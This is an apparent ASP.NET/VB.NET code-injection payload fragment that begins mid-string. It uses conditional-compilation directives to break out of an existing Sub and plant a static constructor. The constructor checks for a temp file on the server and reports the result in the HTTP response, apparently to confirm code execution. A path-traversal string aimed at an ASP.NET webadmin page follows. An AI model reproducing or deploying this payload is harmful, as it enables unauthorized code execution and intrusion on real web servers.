:",1)
#If P=0
End Sub
Shared Sub New
Dim f="C:"&ChrW(92)&"Windows"&ChrW(92)&"Temp"&ChrW(92)&"_dl.tmp"
Dim r=HttpContext.Current.Response
Dim i=System.IO.File.Exists(f)
If i Then
r.Write("Y")
Else
r.Write("SZ=0")
End If
r.End
End Sub'/
Sub R(__ctrl)
#Const P=1
#EndIf
'64d28319/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..